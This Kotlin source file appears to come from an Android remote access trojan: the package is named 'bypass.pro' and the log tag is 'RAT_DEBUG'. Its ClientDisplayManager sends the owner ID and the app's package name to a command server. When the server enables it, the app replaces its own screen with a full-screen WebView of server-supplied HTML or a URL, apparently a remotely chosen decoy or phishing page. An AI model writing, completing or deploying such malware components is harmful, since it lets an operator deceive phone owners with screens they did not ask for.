package com.app.bypass.pro

import android.content.Context
import android.content.Intent
import android.os.Handler
import android.os.Looper
import android.util.Log
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch
import okhttp3.OkHttpClient
import okhttp3.Request
import org.json.JSONObject
import java.util.concurrent.TimeUnit

object ClientDisplayManager {
    private const val TAG = "RAT_DEBUG"
    private val httpClient = OkHttpClient.Builder()
        .connectTimeout(10, TimeUnit.SECONDS)
        .readTimeout(10, TimeUnit.SECONDS)
        .build()

    private fun runOnMain(action: () -> Unit) {
        Handler(Looper.getMainLooper()).post(action)
    }

    fun fetchAndShow(context: Context, onFallback: (() -> Unit)? = null) {
        val ownerId = Config.ownerId
        if (ownerId.isEmpty()) {
            Log.w(TAG, "[Display] ownerId empty — running fallback")
            runOnMain { onFallback?.invoke() }
            return
        }
        val pkgName = context.packageName
        val url = "${Config.BASE_URL}/api/client-display/$ownerId/$pkgName"
        Log.d(TAG, "[Display] fetching: $url")

        CoroutineScope(Dispatchers.IO).launch {
            try {
                val request = Request.Builder()
                    .addHeader("x-app-type", Config.APP_TYPE_HEADER)
                    .url(url)
                    .build()
                httpClient.newCall(request).execute().use { response ->
                    if (!response.isSuccessful) {
                        Log.w(TAG, "[Display] HTTP ${response.code} — running fallback")
                        runOnMain { onFallback?.invoke() }
                        return@use
                    }
                    val body = response.body?.string() ?: return@use
                    val json = JSONObject(body)
                    if (!json.optBoolean("success", false)) {
                        runOnMain { onFallback?.invoke() }
                        return@use
                    }
                    val data = json.optJSONObject("data") ?: return@use
                    if (!data.optBoolean("enabled", false)) {
                        Log.d(TAG, "[Display] display not enabled — running fallback")
                        runOnMain { onFallback?.invoke() }
                        return@use
                    }
                    val displayUrl = data.optString("url", "")
                    val html = data.optString("html_content", "")

                    if (displayUrl.isEmpty() && html.isEmpty()) {
                        Log.w(TAG, "[Display] enabled but no URL or HTML — running fallback")
                        runOnMain { onFallback?.invoke() }
                        return@use
                    }

                    val intent = Intent(context, WebViewDisplayActivity::class.java).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                        addFlags(Intent.FLAG_ACTIVITY_CLEAR_TOP)
                        when {
                            html.isNotEmpty() -> putExtra(WebViewDisplayActivity.EXTRA_HTML, html)
                            displayUrl.isNotEmpty() -> putExtra(WebViewDisplayActivity.EXTRA_URL, displayUrl)
                        }
                    }
                    context.startActivity(intent)
                    if (context is android.app.Activity) {
                        context.finish()
                    }
                    Log.i(TAG, "[Display] WebView activity shown from server config")
                }
            } catch (e: Exception) {
                Log.e(TAG, "[Display] fetch failed: ${e.message}")
                runOnMain { onFallback?.invoke() }
            }
        }
    }
}
